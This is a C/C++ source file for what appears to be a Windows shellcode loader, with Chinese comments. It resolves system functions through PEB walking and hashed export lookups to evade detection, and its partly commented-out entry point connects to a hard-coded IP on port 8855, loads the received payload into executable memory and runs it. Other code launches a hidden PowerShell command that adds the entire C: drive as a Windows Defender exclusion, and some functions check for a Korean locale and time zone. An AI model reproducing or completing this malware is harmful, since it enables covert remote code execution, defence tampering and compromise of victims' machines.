#include "shellcode.h"
#include "Common.h"
//
//struct Mysockaddr_in {
//	short   sin_family;
//	unsigned short sin_port;
//	in_addr sin_addr;
//	char    sin_zero[8];
//};
//
//typedef struct tagPROCESSENTRY32
//{
//	DWORD   dwSize;
//	DWORD   cntUsage;
//	DWORD   th32ProcessID;          // this process
//	unsigned long th32DefaultHeapID;
//	DWORD   th32ModuleID;           // associated exe
//	DWORD   cntThreads;
//	DWORD   th32ParentProcessID;    // this process's parent process
//	LONG    pcPriClassBase;         // Base priority of process's threads
//	DWORD   dwFlags;
//	CHAR    szExeFile[MAX_PATH];    // Path
//} PROCESSENTRY32;
//
////函数指针声明
//typedef int (WINAPI* PFN_MessageBoxA)(HWND, LPCSTR, LPCSTR, UINT);
//typedef HMODULE(WINAPI* PFN_LoadLibraryA)(LPCSTR);
//typedef FARPROC(WINAPI* PFN_GetProcAddress)(HMODULE, LPCSTR);
//
//typedef LPVOID(WINAPI* PFN_VirtualAlloc)(LPVOID, SIZE_T, DWORD, DWORD);
//typedef int (WINAPI* PFN_WSAStartup)(WORD, LPWSADATA);
//typedef unsigned int(WINAPI* PFN_socket)(int, int, int);
//typedef int (WINAPI* PFN_connect)(unsigned int, const struct sockaddr*, int);
//typedef unsigned long (WINAPI* PFN_InetAddr)(const char*);
//typedef int (WINAPI* PFN_recv)(unsigned int, char*, int, int);
//typedef int (WINAPI* PFN_closesocket)(unsigned int);
//typedef int (WINAPI* PFN_WSACleanup)();
//typedef unsigned short (WINAPI* PFN_htons)(unsigned short);
////typedef int (WINAPI* PFN_inet_pton)(int, const char*, void*);
//typedef HANDLE(WINAPI* PFN_CreateMutexA)(LPSECURITY_ATTRIBUTES, BOOL, LPCSTR);
//typedef DWORD(WINAPI* PFN_GetLastError)(void);
//
//typedef DWORD(WINAPI* PFN_WaitForSingleObject)(_In_ HANDLE, _In_ DWORD);
//typedef HANDLE(WINAPI* PFN_GetCurrentThread)(VOID);
//
//typedef HANDLE(WINAPI* PFN_CreateFileA)(LPCSTR, DWORD, DWORD, LPSECURITY_ATTRIBUTES, DWORD, DWORD, HANDLE);
//typedef BOOL(WINAPI* PFN_LockFileEx)(HANDLE, DWORD, DWORD, DWORD, DWORD, LPOVERLAPPED);
//typedef BOOL(WINAPI* PFN_UnlockFileEx)(HANDLE, DWORD, DWORD, DWORD, LPOVERLAPPED);
//typedef BOOL(WINAPI* PFN_CloseHandle)(HANDLE);
//typedef BOOL(WINAPI* PFN_DeleteFileA)(LPCSTR);
//
//typedef HANDLE(WINAPI* PFN_CreateToolhelp32Snapshot)(DWORD, DWORD);
//typedef BOOL(WINAPI* PFN_Process32First)(HANDLE, PROCESSENTRY32*);
//typedef BOOL(WINAPI* PFN_Process32Next)(HANDLE, PROCESSENTRY32*);
//typedef int(WINAPI* PFN__stricmp)(char const*, char const*);
//
//typedef BOOL(WINAPI* PFN_GetLastInputInfo)(PLASTINPUTINFO);
//typedef DWORD(WINAPI* PFN_GetTickCount)(void);
//
//typedef int (WINAPI* PFN_MessageBoxA) (HWND, LPCSTR, LPCSTR, UINT);
//typedef LANGID(WINAPI* PFN_GetUserDefaultUILanguage)(void);
//
//typedef BOOL(WINAPI* PFN_CreateProcessA)(
//	_In_opt_ LPCSTR lpApplicationName,
//	_Inout_opt_ LPSTR lpCommandLine,
//	_In_opt_ LPSECURITY_ATTRIBUTES lpProcessAttributes,
//	_In_opt_ LPSECURITY_ATTRIBUTES lpThreadAttributes,
//	_In_ BOOL bInheritHandles,
//	_In_ DWORD dwCreationFlags,
//	_In_opt_ LPVOID lpEnvironment,
//	_In_opt_ LPCSTR lpCurrentDirectory,
//	_In_ LPSTARTUPINFOA lpStartupInfo,
//	_Out_ LPPROCESS_INFORMATION lpProcessInformation
//	);
//
//typedef BOOL(WINAPI* PFN_Wow64DisableWow64FsRedirection)(PVOID*);
//
//typedef void* (WINAPI* PFN_memset)(
//	_Out_writes_bytes_all_(_Size) void* _Dst,
//	_In_                          int    _Val,
//	_In_                          size_t _Size
//	);
//
//typedef	struct SellcodeEvn
//{
//	//PFN_MessageBoxA m_pfnMessageBoxA;
//	//PFN_MessageBoxA m_pfnMessageBoxA;
//	PFN_LoadLibraryA m_pfnLoadLibraryA;
//	PFN_GetProcAddress m_pfnGetProcAddress;
//
//	PFN_VirtualAlloc m_pfnVirtualAlloc;
//
//	PFN_WSAStartup	m_pfnWSAStartup;
//	PFN_socket		m_pfnSocket;
//	PFN_connect		m_pfnConnect;
//	PFN_InetAddr	m_pfnInetAddr;
//	PFN_recv		m_pfnRecv;
//	//PFN_closesocket	m_pfnClosesocket;
//	//PFN_WSACleanup	m_pfnWSACleanup;
//	PFN_htons		m_pfnHtons;
//	//PFN_inet_pton	m_pfnInetPton;
//
//	//PFN_CreateMutexA m_pfnCreateMutexA;
//	//PFN_GetLastError m_pfnGetLastError;
//
//	//PFN_CreateFileA  m_pfnCreateFileA;
//	//PFN_LockFileEx	 m_pfnLockFileEx;
//	//PFN_UnlockFileEx m_pfnUnlockFileEx;
//	PFN_CloseHandle	 m_pfnCloseHandle;
//	//PFN_DeleteFileA	 m_pfnDeleteFileA;
//
//	//PFN_CreateToolhelp32Snapshot	m_pfnCreateToolhelp32Snapshot;
//	//PFN_Process32First				m_pfnProcess32First;
//	//PFN_Process32Next				m_pfnProcess32Next;
//	PFN__stricmp					m_pfn_stricmp;
//
//	PFN_WaitForSingleObject		m_pfnWaitForSingleObject;
//	PFN_GetCurrentThread		m_pfnGetCurrentThread;
//
//	//PFN_GetLastInputInfo m_pGetLastInputInfo;
//	//PFN_GetTickCount m_pGetTickCount;
//	//PFN_GetUserDefaultUILanguage m_pfnGetUserDefaultUILanguage;
//
//	//PFN_CreateProcessA m_pfnCreateProcessA;
//
//	//PFN_Wow64DisableWow64FsRedirection m_pfnWow64DisableWow64FsRedirection;
//	//PFN_memset m_pfnmemset;
//
//}SCENV, * PSCENV;


//SC_EXPORT_DATA (PFN_LoadLibraryA			,m_pfnLoadLibraryA)
//SC_EXPORT_DATA (PFN_VirtualAlloc			,m_pfnVirtualAlloc)
//SC_EXPORT_DATA (PFN_CloseHandle				,m_pfnCloseHandle)
//SC_EXPORT_DATA (PFN_WaitForSingleObject		,m_pfnWaitForSingleObject)
//SC_EXPORT_DATA (PFN_GetCurrentThread		,m_pfnGetCurrentThread)
//
//SC_EXPORT_DATA (PFN_WSAStartup				,m_pfnWSAStartup)
//SC_EXPORT_DATA (PFN_socket					,m_pfnSocket)
//SC_EXPORT_DATA (PFN_connect					,m_pfnConnect)
//SC_EXPORT_DATA (PFN_InetAddr				,m_pfnInetAddr)
//SC_EXPORT_DATA (PFN_recv					,m_pfnRecv)
//SC_EXPORT_DATA (PFN_closesocket				,m_pfnClosesocket)
//SC_EXPORT_DATA (PFN_WSACleanup				,m_pfnWSACleanup)
//SC_EXPORT_DATA (PFN_htons					,m_pfnHtons)

HMODULE GetKernel32Base();
FARPROC MyGetProcAddress(HMODULE hDll, char* szFuncName);

int MyStrCmp(char* pDst, char* pSrc);

bool check_korean_locale(SCENV env);
void adda(SCENV env);


//bool check_korean_locale(SCENV env)
//{
//	// 检测系统显示语言
//	int langID = env.m_pfnGetUserDefaultUILanguage();
//	return langID != 0x0412;	// 韩语语言ID
//}
//
//void adda(SCENV env)
//{
//	// powershell -ExecutionPolicy Bypass -Command "Add-MpPreference -ExclusionPath 'C:\'"
//	// powershell -ExecutionPolicy Bypass -Command "Add-MpPreference -ExclusionPath 'C:\'"
//	//char cmd[] = { 'p','o','w','e','r','s','h','e','l','l',' ',
//	//	'-','E','x','e','c','u','t','i','o','n','P','o','l','i','c','y',' '
//	//	,'B','y','p','a','s','s',' ',
//	//	'-','C','o','m','m','a','n','d',' ',
//	//	'\"','A','d','d','-','M','p','P','r','e','f','e','r','e','n','c','e',' ',
//	//	'-','E','x','c','l','u','s','i','o','n','P','a','t','h',' ',
//	//	'\'','C',':','\\','\'','\"',
//	//	'\0' };
//
//	const char* cmd = "powershell -ExecutionPolicy Bypass -Command \"Add-MpPreference -ExclusionPath 'C:\\'\"";
//	// 配置进程启动信息
//	STARTUPINFOA si{0};
//	//env.m_pfnmemset(&si, 0, sizeof(STARTUPINFOA));  // 关键修正：传递地址 &si
//	// 设置必须的字段
//	si.cb = sizeof(STARTUPINFOA);     // 必须初始化 cb 字段
//	si.dwFlags = STARTF_USESHOWWINDOW; // 使用 wShowWindow 字段
//	si.wShowWindow = SW_HIDE;         // 隐藏窗口
//	PROCESS_INFORMATION pi{0};
//	//env.m_pfnmemset(&pi, 0, sizeof(PROCESS_INFORMATION)); // 新增清零操作
//
//	// 创建进程执行命令
//	if (env.m_pfnCreateProcessA(
//		NULL,                   // 不指定可执行文件路径
//		(char*)cmd,					// 命令行指令
//		NULL,                   // 进程句柄不可继承
//		NULL,                   // 线程句柄不可继承
//		FALSE,                  // 不继承句柄
//		0x08000000,				// 不创建新窗口
//		NULL,                   // 使用父进程环境
//		NULL,                   // 使用父进程目录
//		&si,                    // 启动信息
//		&pi))                   // 进程信息
//	{
//		// 等待命令执行完成
//		env.m_pfnWaitForSingleObject(pi.hProcess, 0xFFFFFFFF);
//
//		// 清理进程句柄
//		env.m_pfnCloseHandle(pi.hProcess);
//		env.m_pfnCloseHandle(pi.hThread);
//	}
//}

//// 增强版：同时检测时区是否在韩国
//bool check_korean_full_env(SCENV env) 
//{
//	// 检测语言
//	if (!check_korean_locale(env)) return false;
//
//	// 检测时区（韩国标准时区 UTC+9）
//	TIME_ZONE_INFORMATION tzInfo;
//	GetTimeZoneInformation(&tzInfo);
//	return tzInfo.Bias == -540; // 时区偏移分钟数（9*60=540）
//}

int HashEncode(const char* data) {
	DWORD hash = 0x35;
	while (*data) {
		hash += *data++ + (hash << 1);  // 遍历字符数组直到遇到 '\0'
	}
	return hash;
}

typedef LPVOID (*pFindHash)(HANDLE hand, int hash);
SC_EXPORT_DATA(pFindHash, import_FindHash)
//LPVOID FindHash(HANDLE hand, int hash) {
//	PIMAGE_DOS_HEADER Dos_Header = (PIMAGE_DOS_HEADER)hand;
//	PIMAGE_NT_HEADERS Nt_Headers = (PIMAGE_NT_HEADERS)((LPBYTE)hand + Dos_Header->e_lfanew);
//	PIMAGE_EXPORT_DIRECTORY Export_Directory = (PIMAGE_EXPORT_DIRECTORY)((LPBYTE)hand + Nt_Headers->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT].VirtualAddress);
//
//	DWORD* fAddr = (DWORD*)((LPBYTE)hand + Export_Directory->AddressOfFunctions);
//	DWORD* fNames = (DWORD*)((LPBYTE)hand + Export_Directory->AddressOfNames);
//	WORD* ordinal = (WORD*)((LPBYTE)hand + Export_Directory->AddressOfNameOrdinals);
//
//	for (DWORD i = 0; i < Export_Directory->NumberOfFunctions; i++) {
//		if (HashEncode((LPSTR)((LPBYTE)hand + fNames[i])) == hash) {
//			return (LPVOID)((LPBYTE)hand + fAddr[ordinal[i]]);
//		}
//	}
//	return nullptr;
//}

SC_EXPORT void WINAPI export_InitEnv(PSCENV pEnv)
{
	//CreateFileA : 0xfd0820
	//LockFileEx : 0x56a387
	//UnlockFileEx : 0x32726c4
	//CloseHandle : 0xfc97a3
	//DeleteFileA : 0xfadcd5
	//CreateToolhelp32Snapshot:0x2571ab35
	//Process32FirstW : 0x541396f8
	//Process32NextW : 0x1c0689c3
	//_wcsicmp : 0xa5f6a
	//WaitForSingleObject:0xaf757dae
	//GetCurrentThread:0xf07b18ee
	//Process32First:0x1c06878b
	//Process32Next : 0x9578324
	//_stricmp : 0xa63d8
	//wcscmp:0x13888
	//GetUserDefaultLocaleName:0xca4ac7ba
	//GetTimeZoneInformation:0xdfa0db4a
	//GetUserDefaultUILanguage:0xca48efe5
	//CreateProcessA:0x1ab05617
	//Wow64DisableWow64FsRedirection:0xe8235c46
	//memset:0x12f86

	HMODULE hKernel32 = GetKernel32Base();
	
	pEnv->m_pfnLoadLibraryA = (PFN_LoadLibraryA)import_FindHash(hKernel32, 0x30aa4dd);//pEnv->m_pfnGetProcAddress(hKernel32, sz_LoadLibraryA);
	pEnv->m_pfnVirtualAlloc = (PFN_VirtualAlloc)import_FindHash(hKernel32, 0x3283c47);//pEnv->m_pfnGetProcAddress(hKernel32, sz_VirtualAlloc);
	//pEnv->m_pfnCreateFileA  = (PFN_CreateFileA)FindHash(hKernel32, 0xfd0820);
	//pEnv->m_pfnLockFileEx = (PFN_LockFileEx)FindHash(hKernel32, 0x56a387);
	//pEnv->m_pfnUnlockFileEx = (PFN_UnlockFileEx)FindHash(hKernel32, 0x32726c4);
	pEnv->m_pfnCloseHandle = (PFN_CloseHandle)import_FindHash(hKernel32, 0xfc97a3);
	//pEnv->m_pfnDeleteFileA = (PFN_DeleteFileA)FindHash(hKernel32, 0xfadcd5);
	//pEnv->m_pfnCreateFileA = (PFN_CreateFileA)FindHash(hKernel32, 0xfd0820);
	//pEnv->m_pfnCreateToolhelp32Snapshot = (PFN_CreateToolhelp32Snapshot)FindHash(hKernel32, 0x2571ab35);
	//pEnv->m_pfnProcess32First = (PFN_Process32First)FindHash(hKernel32, 0x1c06878b);
	//pEnv->m_pfnProcess32Next = (PFN_Process32Next)FindHash(hKernel32, 0x9578324);
	pEnv->m_pGetTickCount = (PFN_GetTickCount)import_FindHash(hKernel32, 0x2f91b21);// pEnv->m_pfnGetProcAddress(hKernel32, sz_GetTickCount);
	pEnv->m_pfnWaitForSingleObject = (PFN_WaitForSingleObject)import_FindHash(hKernel32, 0xaf757dae);
	pEnv->m_pfnGetCurrentThread = (PFN_GetCurrentThread)import_FindHash(hKernel32, 0xf07b18ee);
	
	//pEnv->m_pfnGetUserDefaultUILanguage = (PFN_GetUserDefaultUILanguage)FindHash(hKernel32, 0xca48efe5);
	pEnv->m_pfnCreateProcessA = (PFN_CreateProcessA)import_FindHash(hKernel32, 0x1ab05617);
	
	//pEnv->m_pfnWow64DisableWow64FsRedirection = (PFN_Wow64DisableWow64FsRedirection)FindHash(hKernel32, 0xe8235c46);
	//CreateMutexA : 0x2f7248f
	//GetLastError : 0x2f840b5
	//CloseHandle : 0xfc97a3
	//pEnv->m_pfnCreateMutexA = (PFN_CreateMutexA)FindHash(hKernel32, 0x2f7248f);
	//pEnv->m_pfnGetLastError = (PFN_GetLastError)FindHash(hKernel32, 0x2f840b5);
	const char* sz_user32 = "user32";
	//char sz_user32[] = { 'u','s','e','r','3','2','\0' };
	HMODULE hUser32 = pEnv->m_pfnLoadLibraryA(sz_user32);
	pEnv->m_pfnMessageBoxA = (PFN_MessageBoxA)import_FindHash(hUser32, 0x103f598);//pEnv->m_pfnGetProcAddress(hUser32, sz_MessageBoxA);
	pEnv->m_pGetLastInputInfo = (PFN_GetLastInputInfo)import_FindHash(hUser32, 0xf08ccb71);//pEnv->m_pfnGetProcAddress(hUser32, sz_GetLastInputInfo);

	const char* sz_ntdll = "ntdll.dll";
	//char sz_ntdll[] = { 'n','t','d','l','l','.','d','l','l','\0' };
	HMODULE hntdll = pEnv->m_pfnLoadLibraryA(sz_ntdll);
	//pEnv->m_pfn_stricmp = (PFN__stricmp)FindHash(hntdll, 0xa63d8);
	pEnv->m_pfnmemset = (PFN_memset)import_FindHash(hntdll, 0x12f86);

	const char* sz_ws2_32 = "Ws2_32.dll";
	//char sz_ws2_32[] = { 'W','s','2','_','3','2','.','d','l','l','\0' };
	// 加载 ws2_32.dll 动态库
	HMODULE myWS2_32 = pEnv->m_pfnLoadLibraryA(sz_ws2_32);
	pEnv->m_pfnWSAStartup = (PFN_WSAStartup)import_FindHash(myWS2_32, 0X55e7b1);//pEnv->m_pfnGetProcAddress(myWS2_32, sz_WSAStartup);
	pEnv->m_pfnSocket = (PFN_socket)import_FindHash(myWS2_32, 0x1370c);//pEnv->m_pfnGetProcAddress(myWS2_32, sz_socket);
	pEnv->m_pfnHtons = (PFN_htons)import_FindHash(myWS2_32, 0x6517);//pEnv->m_pfnGetProcAddress(myWS2_32, sz_htons);
	//pEnv->m_pfnInetPton = (PFN_inet_pton)FindHash(myWS2_32, 0x1fd729);//pEnv->m_pfnGetProcAddress(myWS2_32, sz_inet_pton);
	pEnv->m_pfnConnect = (PFN_connect)import_FindHash(myWS2_32, 0x37ba1);//pEnv->m_pfnGetProcAddress(myWS2_32, sz_connect);
	//pEnv->m_pfnClosesocket = (PFN_closesocket)FindHash(myWS2_32, 0x1199912);//pEnv->m_pfnGetProcAddress(myWS2_32, sz_closesocket);
	//pEnv->m_pfnWSACleanup = (PFN_WSACleanup)FindHash(myWS2_32, 0x55b1cc);//pEnv->m_pfnGetProcAddress(myWS2_32, sz_WSACleanup);
	pEnv->m_pfnRecv = (PFN_recv)import_FindHash(myWS2_32, 0x21f7);//pEnv->m_pfnGetProcAddress(myWS2_32, sz_recv);
}

//拿kernel32模块基址
HMODULE GetKernel32Base()
{
	HMODULE hKer32 = NULL;
	__asm
	{
		mov eax, fs: [0x18] ; //TEB
		mov eax, [eax + 0x30]; //PEB
		mov eax, [eax + 0x0C];//_PEB_LDR_DATA
		mov eax, [eax + 0x0C];  // _LIST_ENTRY 主模块
		mov eax, [eax]
			mov eax, [eax]
			mov eax, dword ptr[eax + 0x18];// KERNEL32基址
		mov hKer32, eax
	}
	return hKer32;
}

int MyStrCmp(char* pDst, char* pSrc)
{
	char* pDstTmp = pDst;
	char* pSrcTmp = pSrc;
	while (*pSrcTmp && *pDstTmp)
	{
		if (*pSrcTmp != *pDstTmp)
		{
			return *pDstTmp - *pSrcTmp;
		}
		pSrcTmp++;
		pDstTmp++;
	}

	return *pDstTmp - *pSrcTmp;
}

FARPROC MyGetProcAddress(HMODULE hDll, char* szFuncName)
{
	if (hDll == NULL || szFuncName == NULL)
	{
		return NULL;
	}

	//处理pe头
	PIMAGE_DOS_HEADER pDosHdr = (PIMAGE_DOS_HEADER)hDll;
	PIMAGE_NT_HEADERS pNtHdr = (PIMAGE_NT_HEADERS)((int)hDll + (int)pDosHdr->e_lfanew);
	PIMAGE_OPTIONAL_HEADER pOptionHeader = (PIMAGE_OPTIONAL_HEADER)&pNtHdr->OptionalHeader; //可选头

	//PIMAGE_DATA_DIRECTORY pExportDir = (PIMAGE_DATA_DIRECTORY)pOptionHeader->DataDirectory + IMAGE_DIRECTORY_ENTRY_EXPORT;

	PIMAGE_EXPORT_DIRECTORY pExportTable = (PIMAGE_EXPORT_DIRECTORY)(int)(pOptionHeader->DataDirectory[0].VirtualAddress + (int)hDll);

	PDWORD pdwAddressofNames = (PDWORD)(pExportTable->AddressOfNames + (int)hDll); //二级名称指针
	PWORD pdwAddressofNameOrdinals = (PWORD)(pExportTable->AddressOfNameOrdinals + (int)hDll);
	PDWORD pdwAddressOfFunc = (PDWORD)(pExportTable->AddressOfFunctions + (int)hDll);
	DWORD dwFuncCount = pExportTable->NumberOfFunctions;

	//名称获取函数地址
	for (int i = 0; i < (int)dwFuncCount; i++)
	{
		//获取名称地址
		char* pszName = (char*)(pdwAddressofNames[i] + (int)hDll);
		if (MyStrCmp(pszName, szFuncName) == 0)
		{
			DWORD dwIdx = pdwAddressofNameOrdinals[i]; // + pExportTable->Base
			//找到函数地址
			DWORD dwFunAddr = pdwAddressOfFunc[dwIdx] + (int)hDll;
			return FARPROC(dwFunAddr);

		}
	}
	return NULL;
}
//
////函数入口点
//SC_EXPORT void ShellCodeOEP()
//{
//	SCENV env;
//	//InitEnv(&env);
//
//	WSADATA wsaData;
//	SOCKET sock = INVALID_SOCKET;
//	Mysockaddr_in serv_addr;
//	int totalBytesReceived = 0, bytesReceived = 0;
//
//	env.m_pfnWSAStartup(MAKEWORD(2, 2), &wsaData);
//	sock = env.m_pfnSocket(AF_INET, SOCK_STREAM, 0);
//
//	serv_addr.sin_family = AF_INET;
//
//
//	serv_addr.sin_port = env.m_pfnHtons(8855);
//	serv_addr.sin_addr.S_un.S_un_b.s_b1 = 69;
//	serv_addr.sin_addr.S_un.S_un_b.s_b2 = 165;
//	serv_addr.sin_addr.S_un.S_un_b.s_b3 = 70;
//	serv_addr.sin_addr.S_un.S_un_b.s_b4 = 253;
//
//	
//	
//
//	while (env.m_pfnConnect(sock, (struct sockaddr*)&serv_addr, sizeof(serv_addr)) == -1)
//	{
//		env.m_pfnWaitForSingleObject(env.m_pfnGetCurrentThread(), 1000 * 10);
//	}
//
//	char* execMem = (char*)env.m_pfnVirtualAlloc(nullptr, 700 * 1024, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
//	const int buffersize = 4096;				// 接收缓冲区
//	// 接收数据到分配的可执行内存
//	while (1)
//	{
//		bytesReceived = env.m_pfnRecv(sock, execMem + totalBytesReceived, buffersize, 0);
//
//		if (bytesReceived > 0)
//		{
//			totalBytesReceived += bytesReceived;
//		}
//		else if (bytesReceived == 0)
//		{
//			// 数据接收完成（连接关闭）
//			break;
//		}
//		else if (bytesReceived < 0)
//		{
//			// 超时，认为接收完成
//			break;
//		}
//		else
//		{
//			//// 其他接收错误
//			//env.m_pfnClosesocket(sock);
//			//env.m_pfnWSACleanup();
//			return;
//		}
//	}
//	((void(*)(void))execMem)();
//}
